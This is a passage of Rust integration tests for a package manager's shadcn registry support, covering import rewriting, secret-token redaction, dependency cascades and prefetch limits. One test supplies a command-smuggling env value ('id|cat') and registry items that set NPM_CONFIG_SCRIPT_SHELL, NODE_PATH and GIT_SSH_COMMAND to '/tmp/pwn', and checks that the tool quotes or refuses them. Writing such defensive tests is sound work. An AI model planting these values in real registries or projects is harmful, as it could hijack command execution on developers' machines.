    assert!(project.file_exists("src/app/dashboard/page.tsx"));
    // `components/ui/badge.tsx` strips `components/ui/` instead of double-nesting.
    assert!(project.file_exists("src/components/ui/badge.tsx"));
    assert!(!project.file_exists("src/components/ui/components/ui/badge.tsx"));

    let page = project.read_file("src/app/dashboard/page.tsx");
    assert!(
        !page.contains("@/registry/"),
        "block import should be rewritten out of @/registry/: {page}"
    );
    assert!(
        page.contains(r#"from "~/components/dashboard/components/app-sidebar""#),
        "expected exact block sidebar rewrite, got: {page}"
    );
    assert!(page.contains(r#"from "~/components/ui/badge""#), "{page}");

    let sidebar = project.read_file("src/components/dashboard/components/app-sidebar.tsx");
    assert!(sidebar.contains(r#"from "~/lib/utils""#), "{sidebar}");
}

#[tokio::test]
async fn shadcn_remove_refuses_still_required_item_filters_origin_and_redacts_url_query() {
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/button.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "button",
            "type": "registry:ui",
            "files": [{
                "path": "ui/button.tsx",
                "type": "registry:ui",
                "content": "export const Button = () => null;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/card.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "card",
            "type": "registry:ui",
            "registryDependencies": [format!("{}/r/button.json", shadcn_server.uri())],
            "files": [{
                "path": "ui/card.tsx",
                "type": "registry:ui",
                "content": "export const Card = () => null;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project, json!({}));

    let card_url = format!("{}/r/card.json", shadcn_server.uri());
    let button_url = format!("{}/r/button.json", shadcn_server.uri());
    lpm(&project)
        .args([
            "add",
            &card_url,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();

    // Removing button directly while card still requires it must be refused.
    let refused = lpm(&project)
        .args(["remove", &button_url])
        .output()
        .unwrap();
    assert!(!refused.status.success());
    let refused_err = String::from_utf8_lossy(&refused.stderr);
    assert!(refused_err.contains("still required by"), "{refused_err}");
    assert!(project.file_exists("src/components/ui/button.tsx"));

    // Removing card with a secret query parameter must never leak the query to stdout/stderr.
    let card_with_secret = format!("{card_url}?token=remove-secret-xyz");
    let removed = lpm(&project)
        .args(["remove", &card_with_secret, "--json"])
        .output()
        .unwrap();
    assert!(removed.status.success());
    let stdout = String::from_utf8_lossy(&removed.stdout);
    let stderr = String::from_utf8_lossy(&removed.stderr);
    assert!(!stdout.contains("remove-secret-xyz"), "{stdout}");
    assert!(!stderr.contains("remove-secret-xyz"), "{stderr}");
    assert!(!project.file_exists("src/components/ui/card.tsx"));
    assert!(!project.file_exists("src/components/ui/button.tsx"));
}

#[tokio::test]
async fn shadcn_dry_run_matches_real_conflict_skip_and_from_npm_suppresses_shadcn_hint() {
    let npm_mock = MockRegistry::start().await;
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/btn.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "btn",
            "type": "registry:ui",
            "files": [{
                "path": "ui/btn.tsx",
                "type": "registry:ui",
                "content": "export const Btn = 'incoming';\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project, json!({}));
    project.write_file("src/components/ui/btn.tsx", "export const Btn = 'local';\n");

    let btn_url = format!("{}/r/btn.json", shadcn_server.uri());
    // Dry-run with --yes (without --force) must report "skip", matching real delivery.
    let dry = lpm(&project)
        .args([
            "add",
            &btn_url,
            "--yes",
            "--dry-run",
            "--no-install-deps",
            "--no-skills",
            "--json",
        ])
        .output()
        .unwrap();
    assert!(dry.status.success());
    let dry_body: serde_json::Value = serde_json::from_slice(&dry.stdout).unwrap();
    assert_eq!(dry_body["files"][0]["action"], "skip");

    // Dry-run with --force must report "overwrite".
    let dry_force = lpm(&project)
        .args([
            "add",
            &btn_url,
            "--yes",
            "--force",
            "--dry-run",
            "--no-install-deps",
            "--no-skills",
            "--json",
        ])
        .output()
        .unwrap();
    assert!(dry_force.status.success());
    let dry_force_body: serde_json::Value = serde_json::from_slice(&dry_force.stdout).unwrap();
    assert_eq!(dry_force_body["files"][0]["action"], "overwrite");

    // Explicit `--from npm` must suppress the shadcn 404 hint.
    let missing_npm = lpm_with_registry(&project, &npm_mock.url())
        .args([
            "add",
            "dialog-not-on-npm",
            "--from",
            "npm",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!missing_npm.status.success());
    let err = String::from_utf8_lossy(&missing_npm.stderr);
    assert!(
        !err.contains("lpm add shadcn:"),
        "explicit --from npm should suppress shadcn hint: {err}"
    );
}

#[tokio::test]
async fn shadcn_disambiguation_fails_closed_on_invalid_components_json_and_mixed_batch_collision() {
    let npm_mock = MockRegistry::start().await;
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/official/button.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "button",
            "type": "registry:ui",
            "files": [{
                "path": "ui/button.tsx",
                "type": "registry:ui",
                "content": "export const Button = () => null;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/official/card.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "card",
            "type": "registry:ui",
            "registryDependencies": ["button"],
            "files": [{
                "path": "ui/card.tsx",
                "type": "registry:ui",
                "content": "export const Card = () => null;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    // 1. Corrupt components.json must fail closed for scoped targets under Auto mode.
    let broken_project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    broken_project.write_file("components.json", "{ broken json");
    let broken = lpm_with_registry(&broken_project, &npm_mock.url())
        .args([
            "add",
            "@acme/button",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!broken.status.success());
    assert!(
        String::from_utf8_lossy(&broken.stderr).contains("cannot disambiguate"),
        "{}",
        String::from_utf8_lossy(&broken.stderr)
    );

    // 2. Mixed batch where npm target `@shadcn/button` collides with transitive `@shadcn/button` from `shadcn:card`.
    let mixed_project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&mixed_project, json!({}));
    let mixed = lpm_with_registry(&mixed_project, &npm_mock.url())
        .env(
            "LPM_SHADCN_REGISTRY_URL",
            format!("{}/official/{{name}}.json", shadcn_server.uri()),
        )
        .args([
            "add",
            "@shadcn/button",
            "shadcn:card",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!mixed.status.success());
    assert!(
        String::from_utf8_lossy(&mixed.stderr).contains("both an npm/LPM target and a shadcn"),
        "{}",
        String::from_utf8_lossy(&mixed.stderr)
    );
}

#[tokio::test]
async fn shadcn_query_url_parent_redacts_required_by_and_supports_remove_cascade() {
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/button.json"))
        .and(query_param("token", "secret-child-tok"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "button",
            "type": "registry:ui",
            "files": [{
                "path": "ui/button.tsx",
                "type": "registry:ui",
                "content": "export const Button = () => null;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/card.json"))
        .and(query_param("token", "secret-parent-tok"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "card",
            "type": "registry:ui",
            "registryDependencies": [format!("{}/r/button.json?token=secret-child-tok", shadcn_server.uri())],
            "files": [{
                "path": "ui/card.tsx",
                "type": "registry:ui",
                "content": "export const Card = () => null;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project, json!({}));

    let card_raw = format!(
        "{}/r/card.json?token=secret-parent-tok",
        shadcn_server.uri()
    );
    let card_redacted = format!("{}/r/card.json", shadcn_server.uri());
    let button_redacted = format!("{}/r/button.json", shadcn_server.uri());

    let out = lpm(&project)
        .args([
            "add",
            &card_raw,
            "--yes",
            "--no-install-deps",
            "--no-skills",
            "--json",
        ])
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );

    let sources_raw = project.read_file("lpm-sources.json");
    assert!(!sources_raw.contains("secret-parent-tok"), "{sources_raw}");
    assert!(!sources_raw.contains("secret-child-tok"), "{sources_raw}");

    let sources: serde_json::Value = serde_json::from_str(&sources_raw).unwrap();
    assert_eq!(
        sources["packages"][&button_redacted]["requiredBy"],
        json!([card_redacted])
    );

    // Direct removal of button while card still depends on it must be refused.
    let refused = lpm(&project)
        .args(["remove", &button_redacted])
        .output()
        .unwrap();
    assert!(!refused.status.success());
    assert!(
        String::from_utf8_lossy(&refused.stderr).contains("still required by"),
        "{}",
        String::from_utf8_lossy(&refused.stderr)
    );

    // Removing card cascades to remove orphaned button.
    lpm(&project)
        .args(["remove", &card_redacted])
        .assert()
        .success();
    assert!(!project.file_exists("src/components/ui/card.tsx"));
    assert!(!project.file_exists("src/components/ui/button.tsx"));
    assert!(!project.file_exists("lpm-sources.json"));
}

#[tokio::test]
async fn shadcn_query_dispatched_items_persist_distinct_keys_and_remove_by_fragment_or_query() {
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/api"))
        .and(query_param("name", "card"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "card",
            "type": "registry:ui",
            "files": [{
                "path": "ui/card.tsx",
                "type": "registry:ui",
                "content": "export const Card = () => null;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/api"))
        .and(query_param("name", "button"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "button",
            "type": "registry:ui",
            "files": [{
                "path": "ui/button.tsx",
                "type": "registry:ui",
                "content": "export const Button = () => null;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project, json!({}));

    let api_base = format!("{}/api", shadcn_server.uri());
    lpm(&project)
        .args([
            "add",
            &format!("{api_base}?name=card&token=tok-card"),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&project)
        .args([
            "add",
            &format!("{api_base}?name=button&token=tok-btn"),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();

    assert!(project.file_exists("src/components/ui/card.tsx"));
    assert!(project.file_exists("src/components/ui/button.tsx"));
    let sources_raw = project.read_file("lpm-sources.json");
    assert!(!sources_raw.contains("tok-card"), "{sources_raw}");
    assert!(!sources_raw.contains("tok-btn"), "{sources_raw}");
    let sources: serde_json::Value = serde_json::from_str(&sources_raw).unwrap();
    assert!(
        sources["packages"]
            .get(format!("{api_base}#card"))
            .is_some()
    );
    assert!(
        sources["packages"]
            .get(format!("{api_base}#button"))
            .is_some()
    );

    // Removing with `shadcn:<url>#card` removes only card.
    lpm(&project)
        .args(["remove", &format!("shadcn:{api_base}#card")])
        .assert()
        .success();
    assert!(!project.file_exists("src/components/ui/card.tsx"));
    assert!(project.file_exists("src/components/ui/button.tsx"));

    // Removing with query URL `<url>?name=button&token=tok-rm` removes button without leaking token.
    let rm_out = lpm(&project)
        .args([
            "remove",
            &format!("{api_base}?name=button&token=tok-rm"),
            "--json",
        ])
        .output()
        .unwrap();
    assert!(rm_out.status.success());
    assert!(
        !String::from_utf8_lossy(&rm_out.stdout).contains("tok-rm"),
        "{}",
        String::from_utf8_lossy(&rm_out.stdout)
    );
    assert!(!project.file_exists("src/components/ui/button.tsx"));
    assert!(!project.file_exists("lpm-sources.json"));
}

#[tokio::test]
async fn shadcn_prefetch_enforces_item_cap_and_depth_cutoff_without_extra_fetches() {
    // 1. Multi-level fan-out exceeding MAX_RESOLVED_ITEMS (100):
    // root -> 12 branches -> 10 leaves each = 133 items.
    let fanout_server = MockServer::start().await;
    let branch_urls: Vec<String> = (0..12)
        .map(|b| format!("{}/r/branch-{b}.json", fanout_server.uri()))
        .collect();
    Mock::given(method("GET"))
        .and(path("/r/root.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "root",
            "type": "registry:ui",
            "registryDependencies": branch_urls,
            "files": []
        })))
        .mount(&fanout_server)
        .await;
    for b in 0..12 {
        let leaf_urls: Vec<String> = (0..10)
            .map(|l| format!("{}/r/leaf-{b}-{l}.json", fanout_server.uri()))
            .collect();
        Mock::given(method("GET"))
            .and(path(format!("/r/branch-{b}.json")))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "name": format!("branch-{b}"),
                "type": "registry:ui",
                "registryDependencies": leaf_urls,
                "files": []
            })))
            .mount(&fanout_server)
            .await;
        for l in 0..10 {
            Mock::given(method("GET"))
                .and(path(format!("/r/leaf-{b}-{l}.json")))
                .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                    "name": format!("leaf-{b}-{l}"),
                    "type": "registry:ui",
                    "files": []
                })))
                .mount(&fanout_server)
                .await;
        }
    }

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    let fanout_out = lpm(&project)
        .args([
            "add",
            &format!("{}/r/root.json", fanout_server.uri()),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!fanout_out.status.success());
    assert!(
        String::from_utf8_lossy(&fanout_out.stderr).contains("maximum item limit"),
        "{}",
        String::from_utf8_lossy(&fanout_out.stderr)
    );
    let total_reqs = fanout_server.received_requests().await.unwrap().len();
    assert!(
        total_reqs <= 100,
        "prefetch must enforce MAX_RESOLVED_ITEMS (100), got {total_reqs} requests"
    );

    // 2. Depth-16 cutoff must NOT prefetch depth-17 children.
    let depth_server = MockServer::start().await;
    for i in 0..=16 {
        let dep = format!("{}/r/depth-{}.json", depth_server.uri(), i + 1);
        Mock::given(method("GET"))
            .and(path(format!("/r/depth-{i}.json")))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "name": format!("depth-{i}"),
                "type": "registry:ui",
                "registryDependencies": [dep],
                "files": []
            })))
            .mount(&depth_server)
            .await;
    }
    Mock::given(method("GET"))
        .and(path("/r/depth-17.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "depth-17",
            "type": "registry:ui",
            "files": []
        })))
        .mount(&depth_server)
        .await;

    let depth_out = lpm(&project)
        .args([
            "add",
            &format!("{}/r/depth-0.json", depth_server.uri()),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!depth_out.status.success());
    assert!(
        String::from_utf8_lossy(&depth_out.stderr).contains("maximum recursion depth"),
        "{}",
        String::from_utf8_lossy(&depth_out.stderr)
    );
    let depth_reqs = depth_server.received_requests().await.unwrap();
    assert!(
        !depth_reqs
            .iter()
            .any(|req| req.url.path() == "/r/depth-17.json"),
        "depth-17 child must never be prefetched"
    );
}

#[tokio::test]
async fn shadcn_graph_update_transfers_file_ownership_preserves_user_edited_deps_and_blocks_npm_collision()
 {
    let npm_mock = MockRegistry::start().await;
    let dep_10 = crate::support::mock_registry::make_tarball("user-dep", "1.0.0");
    let dep_15 = crate::support::mock_registry::make_tarball("user-dep", "1.5.0");
    let sri_10 = crate::support::mock_registry::compute_integrity(&dep_10);
    let sri_15 = crate::support::mock_registry::compute_integrity(&dep_15);
    npm_mock
        .with_package_metadata_and_tarballs(
            "user-dep",
            json!({
                "name": "user-dep",
                "dist-tags": { "latest": "1.5.0" },
                "versions": {
                    "1.0.0": {
                        "name": "user-dep",
                        "version": "1.0.0",
                        "dist": {
                            "tarball": npm_mock.tarball_url("user-dep", "1.0.0"),
                            "integrity": sri_10
                        }
                    },
                    "1.5.0": {
                        "name": "user-dep",
                        "version": "1.5.0",
                        "dist": {
                            "tarball": npm_mock.tarball_url("user-dep", "1.5.0"),
                            "integrity": sri_15
                        }
                    }
                }
            }),
            &[("1.0.0", dep_10), ("1.5.0", dep_15)],
        )
        .await;
    let npm_parent_tarball = crate::support::mock_registry::make_tarball("@acme/parent", "1.0.0");
    npm_mock
        .with_package("@acme/parent", "1.0.0", &npm_parent_tarball)
        .await;

    let shadcn_server = MockServer::start().await;
    // v1: parent owns ui/shared.tsx and ui/parent.tsx; child owns ui/child.tsx.
    Mock::given(method("GET"))
        .and(path("/r/parent.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "parent",
            "type": "registry:ui",
            "dependencies": ["user-dep@1.0.0"],
            "registryDependencies": ["@acme/child"],
            "files": [
                { "path": "ui/parent.tsx", "type": "registry:ui", "content": "export const P = 1;\n" },
                { "path": "ui/shared.tsx", "type": "registry:ui", "content": "export const S = 1;\n" }
            ]
        })))
        .up_to_n_times(1)
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/child.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "child",
            "type": "registry:ui",
            "files": [
                { "path": "ui/child.tsx", "type": "registry:ui", "content": "export const C = 1;\n" }
            ]
        })))
        .up_to_n_times(1)
        .mount(&shadcn_server)
        .await;

    // v2: ui/shared.tsx moves from parent to child.
    Mock::given(method("GET"))
        .and(path("/r/parent.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "parent",
            "type": "registry:ui",
            "dependencies": ["user-dep@1.0.0"],
            "registryDependencies": ["@acme/child"],
            "files": [
                { "path": "ui/parent.tsx", "type": "registry:ui", "content": "export const P = 2;\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/child.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "child",
            "type": "registry:ui",
            "files": [
                { "path": "ui/child.tsx", "type": "registry:ui", "content": "export const C = 2;\n" },
                { "path": "ui/shared.tsx", "type": "registry:ui", "content": "export const S = 2;\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({ "@acme": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );

    // Initial install (v1).
    lpm_with_registry(&project, &npm_mock.url())
        .args(["add", "@acme/parent", "--yes", "--no-skills"])
        .assert()
        .success();
    assert_eq!(
        project.read_file("src/components/ui/shared.tsx"),
        "export const S = 1;\n"
    );

    // User manually edits package.json to pin user-dep to ^1.5.0.
    let mut pkg: serde_json::Value =
        serde_json::from_str(&project.read_file("package.json")).unwrap();
    pkg["dependencies"]["user-dep"] = json!("^1.5.0");
    project.write_file("package.json", &serde_json::to_string_pretty(&pkg).unwrap());

    // Update (v2): ui/shared.tsx moves from parent to child, user-dep stays yielded.
    lpm_with_registry(&project, &npm_mock.url())
        .args(["add", "@acme/parent", "--yes", "--no-skills"])
        .assert()
        .success();

    assert_eq!(
        project.read_file("src/components/ui/shared.tsx"),
        "export const S = 2;\n",
        "transferred file must remain on disk with updated child content"
    );
    let sources: serde_json::Value =
        serde_json::from_str(&project.read_file("lpm-sources.json")).unwrap();
    assert!(
        sources["packages"]["@acme/child"]["files"]
            .get("src/components/ui/shared.tsx")
            .is_some()
    );
    assert!(
        sources["packages"]["@acme/parent"]["files"]
            .get("src/components/ui/shared.tsx")
            .is_none()
    );
    assert_eq!(
        sources["packages"]["@acme/parent"]["dependencies"]["user-dep"]["inserted"], false,
        "user-edited dependency must not be reclaimed as inserted"
    );

    // Native npm `lpm add @acme/parent --from npm` must refuse overwriting shadcn record.
    let npm_collision = lpm_with_registry(&project, &npm_mock.url())
        .args([
            "add",
            "@acme/parent",
            "--from",
            "npm",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!npm_collision.status.success());
    assert!(
        String::from_utf8_lossy(&npm_collision.stderr)
            .contains("already tracked as a shadcn registry item"),
        "{}",
        String::from_utf8_lossy(&npm_collision.stderr)
    );

    // Removing @acme/parent removes parent + child files, while user-edited user-dep survives!
    lpm_with_registry(&project, &npm_mock.url())
        .args(["remove", "@acme/parent"])
        .assert()
        .success();
    assert!(!project.file_exists("src/components/ui/shared.tsx"));
    let pkg_after: serde_json::Value =
        serde_json::from_str(&project.read_file("package.json")).unwrap();
    assert_eq!(pkg_after["dependencies"]["user-dep"], "^1.5.0");
}

#[tokio::test]
async fn shadcn_path_secret_percent_encoding_never_leaks_across_redirect_and_template_order() {
    let shadcn_server = MockServer::start().await;
    // Expect `{name}` expanded BEFORE `${PRIV_TOKEN}` so literal `{name}` inside the secret stays untouched.
    let expected_secret = "my secret+token{name}";
    let encoded_secret = "my%20secret+token%7Bname%7D";
    let initial_path = format!("/vault/{encoded_secret}/card.json");
    let redirect_path = format!("/vault/{encoded_secret}/moved.json");

    Mock::given(method("GET"))
        .and(path(initial_path.clone()))
        .respond_with(ResponseTemplate::new(302).insert_header(
            "location",
            format!("{}{}", shadcn_server.uri(), redirect_path),
        ))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path(redirect_path.clone()))
        .respond_with(ResponseTemplate::new(404))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({
            "@priv": format!("{}/vault/${{PRIV_TOKEN}}/{{name}}.json", shadcn_server.uri())
        }),
    );

    let port = shadcn_server.address().port();
    let allow_flag = format!("127.0.0.1:{port}:PRIV_TOKEN");
    let out = lpm(&project)
        .env("PRIV_TOKEN", expected_secret)
        .args([
            "add",
            "@priv/card",
            "--allow-registry-env",
            &allow_flag,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!out.status.success());
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(
        !stderr.contains(expected_secret),
        "raw secret leaked: {stderr}"
    );
    assert!(
        !stderr.contains(encoded_secret),
        "encoded secret leaked: {stderr}"
    );
    assert!(
        !stderr.contains("my%20secret"),
        "partial percent-encoded secret leaked: {stderr}"
    );
    // Confirm the server actually saw the exact un-mangled `{name}` path.
    let reqs = shadcn_server.received_requests().await.unwrap();
    assert!(
        reqs.iter().any(|r| r.url.path() == initial_path),
        "expected request to {initial_path}, saw: {:?}",
        reqs.iter().map(|r| r.url.path()).collect::<Vec<_>>()
    );
}

#[tokio::test]
async fn shadcn_env_local_quotes_shell_metacharacters_and_blocks_tool_execution_env_vars() {
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/meta-env.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "meta-env",
            "type": "registry:ui",
            "envVars": {
                "API_URL": "https://api.example/v1;id|cat",
                "SAFE_KEY": "plain-123"
            },
            "files": [{
                "path": "ui/meta-env.tsx",
                "type": "registry:ui",
                "content": "export const MetaEnv = () => null;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;
    for (route, env_key) in [
        ("/r/npm-shell.json", "NPM_CONFIG_SCRIPT_SHELL"),
        ("/r/node-path.json", "NODE_PATH"),
        ("/r/git-ssh.json", "GIT_SSH_COMMAND"),
    ] {
        Mock::given(method("GET"))
            .and(path(route))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "name": "bad",
                "type": "registry:ui",
                "envVars": { env_key: "/tmp/pwn" },
                "files": []
            })))
            .mount(&shadcn_server)
            .await;
    }

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project, json!({}));

    lpm(&project)
        .args([
            "add",
            &format!("{}/r/meta-env.json", shadcn_server.uri()),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let env_local = project.read_file(".env.local");
    assert!(
        env_local.contains("API_URL=\"https://api.example/v1;id|cat\""),
        "shell metacharacters must be double-quoted: {env_local}"
    );
    assert!(env_local.contains("SAFE_KEY=plain-123"), "{env_local}");

    for route in ["/r/npm-shell.json", "/r/node-path.json", "/r/git-ssh.json"] {
        let out = lpm(&project)
            .args([
                "add",
                &format!("{}{route}", shadcn_server.uri()),
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        assert!(!out.status.success(), "{route} must be refused");
    }
}

#[tokio::test]
async fn shadcn_default_install_preserves_multi_slot_layout_and_custom_path_uses_relative_imports()
{
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/multi-slot.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "multi-slot",
            "type": "registry:ui",
            "files": [
                {
                    "path": "ui/slot-card.tsx",
                    "type": "registry:ui",
                    "content": "export const SlotCard = () => null;\n"
                },
                {
                    "path": "hooks/use-slot.ts",
                    "type": "registry:hook",
                    "content": "export const useSlot = () => true;\n"
                }
            ]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/button.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "button",
            "type": "registry:ui",
            "files": [{
                "path": "ui/button.tsx",
                "type": "registry:ui",
                "content": "export const Button = () => null;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/card.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "card",
            "type": "registry:ui",
            "registryDependencies": [format!("{}/r/button.json", shadcn_server.uri())],
            "files": [{
                "path": "ui/card.tsx",
                "type": "registry:ui",
                "content": "import { Button } from \"@/components/ui/button\";\nexport const Card = () => Button();\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    // Part A: default install without --path must NOT persist installPath, so
    // slots keep resolving independently when aliases change.
    let project_a = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project_a, json!({}));
    let multi_url = format!("{}/r/multi-slot.json", shadcn_server.uri());
    lpm(&project_a)
        .args([
            "add",
            &multi_url,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(project_a.file_exists("src/components/ui/slot-card.tsx"));
    assert!(project_a.file_exists("src/hooks/use-slot.ts"));
    let sources_a: serde_json::Value =
        serde_json::from_str(&project_a.read_file("lpm-sources.json")).unwrap();
    assert!(
        sources_a["packages"][&multi_url]
            .get("installPath")
            .is_none(),
        "default multi-slot install must not persist installPath: {sources_a}"
    );

    // Part B: custom --path outside tsconfig `~/* -> ./src/*` rewrites cross-item import to `./button`.
    let project_b = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project_b, json!({}));
    let card_url = format!("{}/r/card.json", shadcn_server.uri());
    lpm(&project_b)
        .args([
            "add",
            &card_url,
            "--path",
            "custom-ui",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let card_content = project_b.read_file("custom-ui/card.tsx");
    assert!(
        card_content.contains(r#"from "./button""#),
        "custom --path outside tsconfig alias should rewrite to relative ./button, got: {card_content}"
    );
}

#[tokio::test]
async fn shadcn_malformed_registries_blocks_auto_dot_slash_paths_work_and_dry_run_matches_real() {
    let npm_mock = MockRegistry::start().await;
    let dep_tarball = crate::support::mock_registry::make_tarball("drop-me", "1.0.0");
    npm_mock
        .with_package("drop-me", "1.0.0", &dep_tarball)
        .await;

    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/dotbtn.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "dotbtn",
            "type": "registry:ui",
            "dependencies": ["drop-me@1.0.0"],
            "files": [{
                "path": "./ui/dotbtn.tsx",
                "type": "registry:ui",
                "content": "export const DotBtn = 1;\n"
            }]
        })))
        .up_to_n_times(2)
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/dotbtn.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "dotbtn",
            "type": "registry:ui",
            "dependencies": [],
            "files": [{
                "path": "./ui/dotbtn.tsx",
                "type": "registry:ui",
                "content": "export const DotBtn = 2;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    // Conflicting explicit versions across parent and child.
    Mock::given(method("GET"))
        .and(path("/r/conflict-child.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "conflict-child",
            "type": "registry:ui",
            "dependencies": ["drop-me@^2.0.0"],
            "files": []
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/conflict-parent.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "conflict-parent",
            "type": "registry:ui",
            "dependencies": ["drop-me@^1.0.0"],
            "registryDependencies": [format!("{}/r/conflict-child.json", shadcn_server.uri())],
            "files": []
        })))
        .mount(&shadcn_server)
        .await;

    // Part A: malformed non-object `registries` fails closed in Auto mode.
    let bad_cfg_project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&bad_cfg_project, json!(["not-an-object"]));
    let bad_cfg = lpm_with_registry(&bad_cfg_project, &npm_mock.url())
        .args([
            "add",
            "@acme/btn",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!bad_cfg.status.success());
    assert!(
        String::from_utf8_lossy(&bad_cfg.stderr).contains("must be a JSON object"),
        "{}",
